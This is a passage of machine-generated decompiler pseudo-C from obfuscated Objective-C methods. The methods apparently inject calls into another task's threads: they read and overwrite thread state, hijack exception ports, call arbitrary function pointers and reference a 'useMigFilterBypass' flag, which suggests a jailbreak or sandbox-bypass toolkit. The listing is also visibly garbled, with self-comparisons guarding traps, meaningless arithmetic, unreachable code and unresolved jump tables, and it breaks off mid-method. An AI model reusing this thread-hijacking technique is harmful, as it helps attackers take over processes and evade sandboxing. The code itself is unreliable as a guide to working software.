    *(uint64_t *)((frame + 0x0) - 0x110) = q0;  /* 0x1013bd9b4 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x10) = 0x44;  /* 0x1013bd9bc */
    *(uint64_t *)(frame + 0x1c) = t_d93c;  /* 0x1013bd9c0 */
    uint64_t t_d9d4 = (uint64_t)_thread_get_state(t_d93c, 0x6, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10);  /* 0x1013bd9d4 */
    *(uint64_t *)(frame + 0x1f4) = (t_d9d4 == 0x0 ? 1 : 0);  /* 0x1013bd9e0 */
    if ((t_d9d4 == 0x0 ) goto L_1013bda40;  /* 0x1013bd9f0 */
    goto L_1013bd9f4;  /* 0x1013bd9f0 */
L_1013bd9f8:;
    _pthread_cancel(*(uint64_t *)(r_d930));  /* 0x1013bd9fc */
L_1013bda00:;
L_1013bda04:;
    if ((*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8))) != (*(uint64_t *)(*(uint64_t *)(0x101930000 + 0xeb8)))) goto L_1013bdf38;  /* 0x1013bda18 */
L_1013bda1c:;
    return 0x0;  /* 0x1013bda3c */
    *(uint64_t *)(frame + 0x1d4) = ((*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) == 0x1 ? 1 : 0);  /* 0x1013bda4c */
    if (((*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) == 0x1 ) goto L_1013bdb38;  /* 0x1013bda5c */
    goto L_1013bda60;  /* 0x1013bda5c */
    if (t_d89c == t_d89c) goto L_1013bda7c;  /* 0x1013bda74 */
L_1013bda78:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013bda78 */
L_1013bda7c:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x100) = t_d89c;  /* 0x1013bda7c */
    if (t_d8b0 == t_d8b0) goto L_1013bdaac;  /* 0x1013bdaa4 */
L_1013bdaa8:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013bdaa8 */
L_1013bdaac:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xf0) = t_d8b0;  /* 0x1013bdaac */
    uint64_t v8_dab0 = (*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) + (*(uint32_t *)((frame + 0x0) - 0x110 + 0x10c)) | 0xfffffffb + 0x1 & 0xfffffff3;  /* 0x1013bdab0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10c) = v8_dab0;  /* 0x1013bdab4 */
    *(uint64_t *)((frame + 0x0) - 0x110) = *(uint32_t *)(t_d93c + 0x38);  /* 0x1013bdac4 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x8) = 0x104e;  /* 0x1013bdac4 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10) = jF8qR2vL5c;  /* 0x1013bdad0 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x18) = 0x80000002;  /* 0x1013bdadc */
    *(uint64_t *)(frame + 0x174) = t_d8b0;  /* 0x1013bdae0 */
    goto *(dispatch_101fa4840[t_d8b0]);  /* table 101fa4840, 64 entries; first: 0x1013bdc2c, 0x1013bdaf4, 0x1013bdc54, 0x1013bdb28, 0x1013bdc54, 0x1013bdc58 ... */  /* 0x1013bdaf0 */
    _usleep(0x10002);  /* 0x1013bdafc */
    uint64_t t_db10 = sub_1013e11e8(t_d93c, t_d89c, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, t_d89c, a5);  /* 0x1013bdb10 */
    *(uint64_t *)(frame + 0x164) = t_db10;  /* 0x1013bdb14 */
    goto *(dispatch_101fa4850[t_db10]);  /* table 101fa4850, 64 entries; first: 0x1013bdc54, 0x1013bdb28, 0x1013bdc54, 0x1013bdc58, 0x1013bdc80, 0x1013bdc84 ... */  /* 0x1013bdb24 */
    _usleep(0x10002);  /* 0x1013bdb30 */
    goto L_1013bdc58;  /* 0x1013bdb34 */
L_1013bdb38:;
    *(uint64_t *)(frame + 0x1c4) = (t_d8b0 == t_d8b0 ? 1 : 0);  /* 0x1013bdb40 */
    if ((t_d8b0 == t_d8b0 ) goto L_1013bdb90;  /* 0x1013bdb54 */
    goto L_1013bdb58;  /* 0x1013bdb54 */
    if (t_d89c == t_d89c) goto L_1013bdb74;  /* 0x1013bdb6c */
L_1013bdb70:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013bdb70 */
L_1013bdb74:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x100) = t_d89c;  /* 0x1013bdb80 */
    goto L_1013bdbc4;  /* 0x1013bdb8c */
L_1013bdb90:;
    if (t_d89c == t_d89c) goto L_1013bdbac;  /* 0x1013bdba4 */
L_1013bdba8:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013bdba8 */
L_1013bdbac:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x100) = t_d89c;  /* 0x1013bdbb4 */
L_1013bdbc4:;
    if (t_d8b0 == t_d8b0) goto L_1013bdbe0;  /* 0x1013bdbd8 */
L_1013bdbdc:;
    __builtin_trap();  /* brk ##0xc470 */  /* 0x1013bdbdc */
L_1013bdbe0:;
    *(uint64_t *)((frame + 0x0) - 0x110 + 0xf0) = t_d8b0;  /* 0x1013bdbe4 */
    uint64_t v8_dbe8 = (dispatch_table_101fa4850[t_db10] & 0x80000002) ^ 0x80000002 & (dispatch_table_101fa4850[t_db10] & 0x80000002) & 0x80000002;  /* 0x1013bdbe8 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10c) = v8_dbe8;  /* 0x1013bdbec */
    *(uint64_t *)((frame + 0x0) - 0x110) = *(uint32_t *)(t_d93c + 0x38);  /* 0x1013bdbf8 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x8) = 0x80000002;  /* 0x1013bdbf8 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x10) = jF8qR2vL5c;  /* 0x1013bdc04 */
    *(uint64_t *)((frame + 0x0) - 0x110 + 0x18) = 0x80000002;  /* 0x1013bdc10 */
    *(uint64_t *)(frame + 0x174) = t_d8b0;  /* 0x1013bdc14 */
    goto *(dispatch_101fa4840[t_d8b0]);  /* table 101fa4840, 64 entries; first: 0x1013bdc2c, 0x1013bdaf4, 0x1013bdc54, 0x1013bdb28, 0x1013bdc54, 0x1013bdc58 ... */  /* 0x1013bdc28 */
    uint64_t t_dc3c = sub_1013e11e8(t_d93c, t_d89c, (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, t_d89c, a5);  /* 0x1013bdc3c */
    *(uint64_t *)(frame + 0x154) = t_dc3c;  /* 0x1013bdc40 */
    goto *(dispatch_101fa4860[t_dc3c]);  /* table 101fa4860, 64 entries; first: 0x1013bdc54, 0x1013bdc58, 0x1013bdc80, 0x1013bdc84, 0x1013bdcbc, 0x1013bde8c ... */  /* 0x1013bdc50 */
    goto L_1013bd9f8;  /* 0x1013bdc54 */
L_1013bdc58:;
    uint64_t t_dc60 = sub_101418f90(*(uint64_t *)(t_d93c + 0x40), *(uint32_t *)(t_d93c + 0x58), (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, t_d89c, a5);  /* 0x1013bdc60 */
    uint64_t t_dc68 = sub_1013e1300(t_d93c, *(uint32_t *)(t_d93c + 0x58), (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, t_d89c, a5);  /* 0x1013bdc68 */
    *(uint64_t *)(frame + 0x124) = t_dc68;  /* 0x1013bdc6c */
    goto *(dispatch_101fa4870[t_dc68]);  /* table 101fa4870, 64 entries; first: 0x1013bdc80, 0x1013bdc84, 0x1013bdcbc, 0x1013bde8c, 0x1013bdcec, 0x1013bde8c ... */  /* 0x1013bdc7c */
    goto L_1013bd9f8;  /* 0x1013bdc80 */
L_1013bdc84:;
L_1013bdc8c:;
    _usleep(0x30002);  /* 0x1013bdc94 */
    uint64_t t_dc9c = sub_101418fa4(t_d89c, *(uint32_t *)(t_d93c + 0x58), (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, t_d89c, a5);  /* 0x1013bdc9c */
    *(uint64_t *)(frame + 0xf4) = (t_dc9c == 0x80000002 ? 1 : 0);  /* 0x1013bdca8 */
    if ((t_dc9c == 0x80000002 ) goto L_1013bde8c;  /* 0x1013bdcb8 */
    goto L_1013bdcbc;  /* 0x1013bdcb8 */
    uint64_t t_dccc = sub_1013e5c94(t_dc9c + (*(uint32_t *)(0x1820f8002)), *(uint32_t *)(t_d93c + 0x58), (frame + 0x0) - 0x110, (frame + 0x0) - 0x110 - 0x10, t_d89c, a5);  /* 0x1013bdccc */
    *(uint64_t *)(frame + 0xe4) = (t_dccc == 0x80000002 ? 1 : 0);  /* 0x1013bdcd8 */
    if ((t_dccc == 0x80000002 ) goto L_1013bde8c;  /* 0x1013bdce8 */
    goto L_1013bdcec;  /* 0x1013bdce8 */
    _usleep(0x80000002);  /* 0x1013bdcf4 */
    uint64_t v8_dd14 = (*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148))) - 0x80000002 | ~ t_dccc & ~ (t_dccc & (*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148))));  /* 0x1013bdd14 */
    _bzero((frame + 0x0) - 0x110 - 0x10 - 0x1, 0x80000002);  /* 0x1013bdd24 */
    uint64_t t_dd34 = sub_1013e62f4(v8_dd14 + 0x80000002, (frame + 0x0) - 0x110 - 0x10 - 0x1, 0x80000002, (frame + 0x0) - 0x110 - 0x10, t_d89c, a5);  /* 0x1013bdd34 */
    *(uint64_t *)((frame + 0x0) - 0x110 - 0x10 - 0x1 - 0x10) = *(uint64_t *)(t_d93c + 0x48);  /* 0x1013bdd3c */
    uint64_t t_dd50 = (uint64_t)_memmem((frame + 0x0) - 0x110 - 0x10 - 0x1, 0x80000002, (frame + 0x0) - 0x110 - 0x10 - 0x1 - 0x10);  /* 0x1013bdd50 */
    *(uint64_t *)(frame + 0xd4) = (t_dd50 == 0x80000002 ? 1 : 0);  /* 0x1013bdd5c */
    if ((t_dd50 == 0x80000002 ) goto L_1013bde60;  /* 0x1013bdd6c */
    goto L_1013bdd70;  /* 0x1013bdd6c */
    *(uint64_t *)(frame + 0x20) = (t_dd50 - 0x7f1b78dbac8b0002) - (frame + 0x0) - 0x110 - 0x10 - 0x1 + 0x7f1b78dbac8b0002 + 0x80000002;  /* 0x1013bdd90 */
    _bzero((frame + 0x0) - 0x110 - 0x10 - 0x1, 0x80000002);  /* 0x1013bdd9c */
    uint64_t v9_ddd4 = (t_dd50 - 0x7f1b78dbac8b0002) - (frame + 0x0) - 0x110 - 0x10 - 0x1 + 0x7f1b78dbac8b0002 & 0x80000002 + (t_dd50 - 0x7f1b78dbac8b0002) - (frame + 0x0) - 0x110 - 0x10 - 0x1 + 0x7f1b78dbac8b0002 | 0x80000002;  /* 0x1013bddd4 */
    uint64_t t_dddc = sub_1013e5c94((t_dccc & (*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148)) - 0x0)) + v9_ddd4, 0x80000002, (frame + 0x0) - 0x110 - 0x10 - 0x1 - 0x10, 0x80000002, t_d89c, a5);  /* 0x1013bdddc */
    uint64_t v0_de04 = (t_dd50 - 0x7f1b78dbac8b0002) - (frame + 0x0) - 0x110 - 0x10 - 0x1 + 0x7f1b78dbac8b0002 + 0x80000002 + (t_dccc & (*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148))));  /* 0x1013bde04 */
    uint64_t t_de08 = sub_1013e5c94(v0_de04, 0x80000002, (frame + 0x0) - 0x110 - 0x10 - 0x1 - 0x10, 0x80000002, t_d89c, a5);  /* 0x1013bde08 */
    /* 0x1013bde18: ccmp x0, x8, #4, ne */
    /* 0x1013bde1c: ccmp x21, #0, #4, eq */
    *(uint64_t *)(frame + 0xc4) = (t_dddc == 0x80000002 ? 1 : 0);  /* 0x1013bde24 */
    if ((t_dddc == 0x80000002 ) goto L_1013bde60;  /* 0x1013bde34 */
    goto L_1013bde38;  /* 0x1013bde34 */
    uint64_t t_de3c = sub_101418f00(useMigFilterBypass, 0x80000002, (frame + 0x0) - 0x110 - 0x10 - 0x1 - 0x10, 0x80000002, t_d89c, a5);  /* 0x1013bde3c */
    *(uint64_t *)(frame + 0xb4) = (t_de3c == (*(uint64_t *)(t_d93c + 0x8)) ? 1 : 0);  /* 0x1013bde4c */
    if ((t_de3c == (*(uint64_t *)(t_d93c + 0x8)) ) goto L_1013bdf0c;  /* 0x1013bde5c */
    goto L_1013bde60;  /* 0x1013bde5c */
    *(uint64_t *)(frame + 0x84) = 0x0;  /* 0x1013bde74 */
    goto L_1013bdeb4;  /* dispatch[0] */  /* 0x1013bde88 */
    *(uint64_t *)(frame + 0x84) = 0x0;  /* 0x1013bdea0 */
    goto L_1013bdeb4;  /* dispatch[0] */  /* 0x1013bdeb0 */
    goto L_1013bdc8c;  /* 0x1013bdeb8 */
L_1013bdebc:;
    uint64_t t_dec4 = sub_101418f90(*(uint64_t *)(t_d93c + 0x40), 0x80000002, (frame + 0x0) - 0x110 - 0x10 - 0x1 - 0x10, 0x80000002, t_d89c, a5);  /* 0x1013bdec4 */
    _thread_set_exception_ports(*(uint32_t *)(t_d93c + 0x38), 0x80000002, jF8qR2vL5c, 0x80000002, 0x80000002);  /* 0x1013bdee0 */
    *(uint64_t *)(frame + 0x74) = *(uint32_t *)(frame + 0x34);  /* 0x1013bdee4 */
    goto *(dispatch_101fa48e0[*(uint32_t *)(frame + 0x34)]);  /* table 101fa48e0, 64 entries; first: 0x1013bdef8, 0x1013bdefc, 0x1013bdfb4, 0x1013bdfcc, 0x1013be04c, 0x1013be074 ... */  /* 0x1013bdef4 */
    goto L_1013bda04;  /* 0x1013bdef8 */
L_1013bdefc:;
    _usleep(0x10002);  /* 0x1013bdf04 */
    goto L_1013bda04;  /* 0x1013bdf08 */
L_1013bdf0c:;
    uint64_t t_df10 = sub_101418eec(useMigFilterBypass, 0x80000002, jF8qR2vL5c, 0x80000002, 0x80000002, a5);  /* 0x1013bdf10 */
    uint64_t t_df30 = sub_1013e5e98((t_dccc & (*(uint64_t *)(*(uint64_t *)(0x101931000 + 0x148)))) + t_dddc, t_df10, jF8qR2vL5c, 0x80000002, 0x80000002, a5);  /* 0x1013bdf30 */
    goto L_1013bdebc;  /* 0x1013bdf34 */
L_1013bdf38:;
    ___stack_chk_fail(t_df30, t_df10, jF8qR2vL5c);  /* 0x1013bdf38 */
}

- (void)mN4xK7pD9s:(unsigned long long)mN4xK7pD9s withState:(void *)withState pc:(unsigned long long)pc lr:(unsigned long long)lr
{
    uint8_t frame[0x1a0];
    uint64_t t_e264;
    uint64_t t_e27c;
    uint64_t t_e2e0;
    uint64_t t_e2ec;
    uint64_t t_e2fc;
    uint64_t t_e308;
    uint64_t t_e314;
    uint64_t t_e320;
    uint64_t t_e350;
    uint64_t t_e388;
L_1013be088:;
    *(uint64_t *)(frame + 0x104) = 0x101fa4910;  /* 0x1013be0c8 */
    *(uint64_t *)(frame + 0x100) = ((*(uint32_t *)(0x102083ef4)) == 0x0 ? 1 : 0);  /* 0x1013be0f0 */
    *(uint64_t *)(frame + 0xf4) = 0x101fa2ae0;  /* 0x1013be0f4 */
    *(uint64_t *)(frame + 0xf0) = 0x3f;  /* 0x1013be0fc */
    *(uint64_t *)(frame + 0xe4) = 0x101fa4920;  /* 0x1013be108 */
    *(uint64_t *)(frame + 0xd4) = 0x101fa4930;  /* 0x1013be114 */
    *(uint64_t *)(frame + 0xc4) = 0x101fa2ae0;  /* 0x1013be118 */
    *(uint64_t *)(frame + 0xc0) = 0x42;  /* 0x1013be120 */
    *(uint64_t *)(frame + 0xb4) = 0x101fa4940;  /* 0x1013be12c */
    *(uint64_t *)(frame + 0xa4) = 0x101fa2ae0;  /* 0x1013be130 */
    *(uint64_t *)(frame + 0xa0) = 0x44;  /* 0x1013be138 */
    *(uint64_t *)(frame + 0x94) = 0x101fa4950;  /* 0x1013be144 */
    *(uint64_t *)(frame + 0x84) = 0x101fa2ae0;  /* 0x1013be148 */
    *(uint64_t *)(frame + 0x80) = 0x46;  /* 0x1013be150 */
    *(uint64_t *)(frame + 0x74) = 0x101fa4960;  /* 0x1013be15c */
    *(uint64_t *)(frame + 0x64) = 0x101fa2ae0;  /* 0x1013be160 */
    *(uint64_t *)(frame + 0x60) = 0x48;  /* 0x1013be168 */
    *(uint64_t *)(frame + 0x54) = 0x101fa2ae0;  /* 0x1013be16c */
    *(uint64_t *)(frame + 0x50) = 0x4e;  /* 0x1013be174 */
    *(uint64_t *)(frame + 0x44) = 0x101fa4970;  /* 0x1013be180 */
    *(uint64_t *)(frame + 0x34) = 0x101fa4980;  /* 0x1013be18c */
    *(uint64_t *)(frame + 0x24) = 0x101fa2ae0;  /* 0x1013be190 */
    *(uint64_t *)(frame + 0x20) = 0x4c;  /* 0x1013be198 */
    *(uint64_t *)(frame + 0x14) = 0x101fa4990;  /* 0x1013be1a4 */
    *(uint64_t *)(frame + 0x4) = 0x101fa2ae0;  /* 0x1013be1a8 */
    *(uint64_t *)(frame + 0x0) = 0x4e;  /* 0x1013be1ac */
    if (((*(uint32_t *)(0x102083ef4)) == 0x0 ) goto L_1013be1b8;  /* 0x1013be1b4 */
    goto L_1013be25c;  /* 0x1013be1b4 */
    *(uint8_t *)(0x101f9fd9e) = 0x1 | (0x9e & ~ 0xd);  /* 0x1013be1e4 */
    *(uint8_t *)(0x101f9fd9e + 0x1) = 0xffffff72;  /* 0x1013be1f0 */
    *(uint8_t *)(0x101f9fd9e + 0x2) = (0x5c | ~ 0xa3) & 0xa3;  /* 0x1013be214 */
    *(uint8_t *)(0x101f9fd98) = 0x70;  /* 0x1013be22c */
    *(uint8_t *)(0x101f9fd98 + 0x1) = 0x77;  /* 0x1013be244 */
    *(uint8_t *)(0x101f9fd98 + 0x2) = 0x7c;  /* 0x1013be258 */
    *(uint64_t *)(0x102083ef4) = 0x1;  /* 0x1013be260 */
    uint64_t t_e264 = sub_1013ff120(self, a1, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be264 */
    *(uint64_t *)(frame + 0xe0) = t_e264;  /* 0x1013be268 */
    goto *(dispatch_101fa4920[t_e264]);  /* table 101fa4920, 64 entries; first: 0x1013be27c, 0x1013be2d0, 0x1013be344, 0x1013be3e0, 0x1013be37c, 0x1013be400 ... */  /* 0x1013be278 */
    uint64_t t_e27c = sub_1013ff120(t_e264, a1, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be27c */
    *(uint64_t *)(frame + 0x40) = t_e27c;  /* 0x1013be280 */
    goto *(dispatch_101fa4970[t_e27c]);  /* table 101fa4970, 64 entries; first: 0x1013be294, 0x1013be49c, 0x1013be2b0, 0x1013be47c, 0x1013be498, 0x1013be49c ... */  /* 0x1013be290 */
    *(uint64_t *)(frame + 0x30) = (pc == 0x0 ? 1 : 0);  /* 0x1013be29c */
    if ((pc == 0x0 ) goto L_1013be47c;  /* 0x1013be2ac */
    goto L_1013be2b0;  /* 0x1013be2ac */
    *(uint64_t *)(frame + 0x10) = (lr == 0x0 ? 1 : 0);  /* 0x1013be2bc */
    if ((lr == 0x0 ) goto L_1013be49c;  /* 0x1013be2cc */
    goto L_1013be498;  /* 0x1013be2cc */
    uint64_t t_e2e0 = sub_1013bbfac(0x101f9fd98, a1, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be2e0 */
    uint64_t t_e2ec = sub_1013bbf6c((*(uint8_t *)(withState + 0x10f)) << 0x18, t_e2e0, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be2ec */
    uint64_t t_e2fc = sub_1013bbfac(0x101f9fd9e, t_e2e0, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be2fc */
    uint64_t t_e308 = sub_1013bbf6c((*(uint8_t *)(withState + 0x10f)) << 0x18, t_e2fc, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be308 */
    uint64_t t_e314 = sub_1013bbf58(pc, t_e2fc, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be314 */
    uint64_t t_e320 = sub_1013bbf58(lr, t_e2fc, mN4xK7pD9s, withState, pc, lr);  /* 0x1013be320 */
    *(uint64_t *)(frame + 0xd0) = (pc == 0x0 ? 1 : 0);  /* 0x1013be330 */
    if ((pc == 0x0 ) goto L_1013be3e0;  /* 0x1013be340 */
    goto L_1013be344;  /* 0x1013be340 */
    uint64_t t_e350 = sub_1013bc880(mN4xK7pD9s, pc, t_e2ec, withState, pc, lr);  /* 0x1013be350 */
    *(uint64_t *)(frame + 0xb0) = (lr == 0x0 ? 1 : 0);  /* 0x1013be368 */
    if ((lr == 0x0 ) goto L_1013be400;  /* 0x1013be378 */
    goto L_1013be37c;  /* 0x1013be378 */
    uint64_t t_e388 = sub_1013bc880(mN4xK7pD9s, lr, t_e308, withState, pc, lr);  /* 0x1013be388 */
    *(uint64_t *)(withState + 0x10c) = (*(uint32_t *)(withState + 0x10c)) & 0xfffffff1;  /* 0x1013be3a8 */
    *(uint64_t *)(frame + 0x90) = (pc == 0x0 ? 1 : 0);  /* 0x1013be3ac */
    if ((pc == 0x0 ) goto L_1013be42c;  /* 0x1013be3bc */
    goto L_1013be3c0;  /* 0x1013be3bc */
    *(uint64_t *)(frame + 0x70) = (lr == 0x0 ? 1 : 0);  /* 0x1013be3cc */
    if ((lr == 0x0 ) goto L_1013be44c;  /* 0x1013be3dc */
    goto L_1013be448;  /* 0x1013be3dc */
    *(uint64_t *)(frame + 0xb0) = (lr == 0x0 ? 1 : 0);  /* 0x1013be3ec */
    if ((lr == 0x0 ) goto L_1013be400;  /* 0x1013be3fc */
    goto L_1013be37c;  /* 0x1013be3fc */
    *(uint64_t *)(withState + 0x10c) = (*(uint32_t *)(withState + 0x10c)) & 0xfffffff1;  /* 0x1013be414 */
    *(uint64_t *)(frame + 0x90) = (pc == 0x0 ? 1 : 0);  /* 0x1013be418 */
    if ((pc == 0x0 ) goto L_1013be42c;  /* 0x1013be428 */
    goto L_1013be3c0;  /* 0x1013be428 */
    *(uint64_t *)(frame + 0x70) = (lr == 0x0 ? 1 : 0);  /* 0x1013be434 */
    if ((lr == 0x0 ) goto L_1013be44c;  /* 0x1013be444 */
    goto L_1013be448;  /* 0x1013be444 */
    *(uint64_t *)(withState + 0xf0) = 0x0;  /* 0x1013be448 */
    if (((x30 ^ x30 >> 62) & 1) == 0) goto L_1013be478;  /* 0x1013be470 */
L_1013be474:;
    __builtin_trap();  /* brk ##0xc471 */  /* 0x1013be474 */
L_1013be478:;
    goto L_1013bdf3c;  /* 0x1013be478 */
L_1013be47c:;
    *(uint64_t *)(frame + 0x180) = (lr == 0x0 ? 1 : 0);  /* 0x1013be484 */
    goto *(*(uint64_t *)((*(uint64_t *)(frame + 0x184)) + (lr == 0x0 ? 1 : 0)));  /* unresolved indirect jump */  /* 0x1013be494 */
    return t_e388;  /* 0x1013be4b8 */
}

- (unsigned long long)cJ9sD4kV7n:(int)cJ9sD4kV7n functionName:(const char *)functionName functionPointer:(void *)functionPointer args:(unsigned long long)args argCount:(unsigned long long)argCount
{
    uint8_t frame[0x20];
L_1013be4bc:;
    *(uint64_t *)(frame + 0x0) = argCount;  /* 0x1013be4f4 */
    [self pL6rY9nF4k:cJ9sD4kV7n exceptionPort:self->_firstExceptionPort lrMarker:((self->_firstThreadReturnTrap) == 0x0 ? 0x201 : self->_firstThreadReturnTrap) functionName:functionName functionPointer:functionPointer args:args argCount:functionPointer];  /* 0x1013be4fc */
    return 0;  /* 0x1013be508 */
}

- (unsigned long long)vC3tH8qM2w:(void *)vC3tH8qM2w timeout:(unsigned long long)timeout exceptionPort:(unsigned long long)exceptionPort lrMarker:(unsigned long long)lrMarker functionName:(unsigned long long)functionName functionPointer:(unsigned long long)functionPointer args:(unsigned long long)args argCount:(unsigned long long)argCount
{
    uint8_t frame[0x2d0];
    uint64_t r_f03c;
    uint64_t r_f054;
    uint64_t r_f1a0;
    uint64_t t_eef8;
    uint64_t t_ef34;
    uint64_t t_ef88;
    uint64_t t_efa8;
    uint64_t t_efe8;
    uint64_t t_f00c;
    uint64_t t_f044;
    uint64_t t_f0b0;
    uint64_t t_f0f0;
    uint64_t t_f0fc;
    uint64_t t_f108;
    uint64_t t_f12c;
    uint64_t t_f184;
    uint64_t t_f1dc;
L_1013be50c:;
    *(uint64_t *)(frame + 0x168) = functionName;  /* 0x1013be534 */
    *(uint64_t *)(frame + 0x190) = lrMarker;  /* 0x1013be538 */
    *(uint64_t *)(frame + 0x198) = vC3tH8qM2w;  /* 0x1013be538 */
    *(uint64_t *)(frame + 0x180) = exceptionPort;  /* 0x1013be53c */
    *(uint64_t *)(frame + 0x1a0) = self;  /* 0x1013be544 */
    *(uint64_t *)(frame + 0x2b0) = 0x101fa49a0;  /* 0x1013be558 */
    *(uint64_t *)(frame + 0x2ac) = ((*(uint32_t *)(0x102083efc)) == 0x0 ? 1 : 0);  /* 0x1013be570 */
    *(uint64_t *)(frame + 0x2a0) = 0x101fa2ae0;  /* 0x1013be584 */
    *(uint64_t *)(frame + 0x29c) = 0x50;  /* 0x1013be594 */
    *(uint64_t *)(frame + 0x290) = 0x101fa49b0;  /* 0x1013be598 */
    *(uint64_t *)(frame + 0x280) = 0x101fa2ae0;  /* 0x1013be59c */
    *(uint64_t *)(frame + 0x27c) = 0x52;  /* 0x1013be5ac */
    *(uint64_t *)(frame + 0x270) = 0x101fa49c0;  /* 0x1013be5b0 */
    *(uint64_t *)(frame + 0x260) = 0x101fa49d0;  /* 0x1013be5c4 */
    *(uint64_t *)(frame + 0x250) = 0x101fa49e0;  /* 0x1013be5c8 */
    *(uint64_t *)(frame + 0x240) = 0x101fa49f0;  /* 0x1013be5dc */
    *(uint64_t *)(frame + 0x230) = 0x101fa4a00;  /* 0x1013be5e0 */
    *(uint64_t *)(frame + 0x220) = 0x101fa2ae0;  /* 0x1013be5e4 */
    *(uint64_t *)(frame + 0x210) = 0x101fa4a10;  /* 0x1013be5f4 */
    *(uint64_t *)(frame + 0x200) = 0x101fa4a20;  /* 0x1013be600 */
    *(uint64_t *)(frame + 0x21c) = 0x5f;  /* 0x1013be60c */
    *(uint64_t *)(frame + 0x1f0) = 0x101fa4a30;  /* 0x1013be610 */
    *(uint64_t *)(frame + 0x1e0) = 0x101fa4a40;  /* 0x1013be61c */
    *(uint64_t *)(frame + 0x1d0) = 0x101fa2ae0;  /* 0x1013be620 */
    *(uint64_t *)(frame + 0x1cc) = 0x5e;  /* 0x1013be628 */
    *(uint64_t *)(frame + 0x1c0) = 0x101fa2ae0;  /* 0x1013be62c */
    *(uint64_t *)(frame + 0x1bc) = 0x5e;  /* 0x1013be630 */
    *(uint64_t *)(frame + 0x1b0) = 0x101fa2ae0;  /* 0x1013be634 */
    *(uint64_t *)(frame + 0x1ac) = 0x5f;  /* 0x1013be638 */
    if (((*(uint32_t *)(0x102083efc)) == 0x0 ) goto L_1013be644;  /* 0x1013be640 */
    goto L_1013beecc;  /* 0x1013be640 */
    *(uint8_t *)(0x101f9fe60) = 0xaf & (0x52 | ~ 0x7);  /* 0x1013be66c */
    *(uint8_t *)(0x101f9fe60 + 0x1) = 0x6f;  /* 0x1013be680 */
    *(uint8_t *)(0x101f9fe60 + 0x2) = 0x6f;  /* 0x1013be698 */
    *(uint8_t *)(0x101f9fe60 + 0x3) = 0x83;  /* 0x1013be6b8 */
    *(uint8_t *)(0x101f9fe60 + 0x4) = 0x71;  /* 0x1013be6d0 */
    *(uint8_t *)(0x101f9fe60 + 0x5) = 0x6d;  /* 0x1013be6e4 */
    *(uint8_t *)(0x101f9fe60 + 0x6) = (0x32 & ~ 0x51) | 0x41;  /* 0x1013be700 */
    *(uint8_t *)(0x101f9fe60 + 0x7) = 0x74;  /* 0x1013be710 */
    *(uint8_t *)(0x101f9fe60 + 0x8) = 0xffffff65;  /* 0x1013be71c */
    *(uint8_t *)(0x101f9fe60 + 0x9) = 0x64;  /* 0x1013be728 */
    *(uint8_t *)(0x101f9fe60 + 0xa) = 0x8a | (0x75 & ~ 0xaa);  /* 0x1013be748 */
    *(uint8_t *)(0x101f9fe60 + 0xb) = 0x74;  /* 0x1013be758 */
    *(uint8_t *)(0x101f9fe60 + 0xc) = 0x5;  /* 0x1013be774 */
    *(uint8_t *)(0x101f9fe60 + 0xd) = 0x61;  /* 0x1013be784 */
    *(uint8_t *)(0x101f9fe60 + 0xe) = 0x71;  /* 0x1013be798 */
    *(uint8_t *)(0x101f9fe60 + 0xf) = (0x6a & ~ 0x5a) | 0x10 ^ 0x10;  /* 0x1013be7b8 */
    *(uint8_t *)(0x101f9fe60 + 0x10) = 0x61;  /* 0x1013be7c4 */
    *(uint8_t *)(0x101f9fe60 + 0x11) = 0x66;  /* 0x1013be7d4 */
    *(uint8_t *)(0x101f9fe60 + 0x12) = 0x74;  /* 0x1013be7e4 */
    *(uint8_t *)(0x101f9fe60 + 0x13) = 0x65;  /* 0x1013be7f4 */
    *(uint8_t *)(0x101f9fe60 + 0x14) = 0x72;  /* 0x1013be804 */
    /* 0x1013be810: bfxil w11, w12, #0, #5 */
    *(uint8_t *)(0x101f9fe60 + 0x15) = 0x3f;  /* 0x1013be814 */
    *(uint8_t *)(0x101f9fe60 + 0x16) = 0xffffff25;  /* 0x1013be820 */
    *(uint8_t *)(0x101f9fe60 + 0x17) = 0x73;  /* 0x1013be830 */
    *(uint8_t *)(0x101f9fe60 + 0x18) = 0x3f;  /* 0x1013be844 */
    *(uint8_t *)(0x101f9fe60 + 0x19) = (0xeb | ~ 0x34) & 0x34;  /* 0x1013be860 */
    *(uint8_t *)(0x101f9fe60 + 0x1a) = 0x75;  /* 0x1013be878 */
    *(uint8_t *)(0x101f9fe60 + 0x1b) = 0x9c;  /* 0x1013be884 */
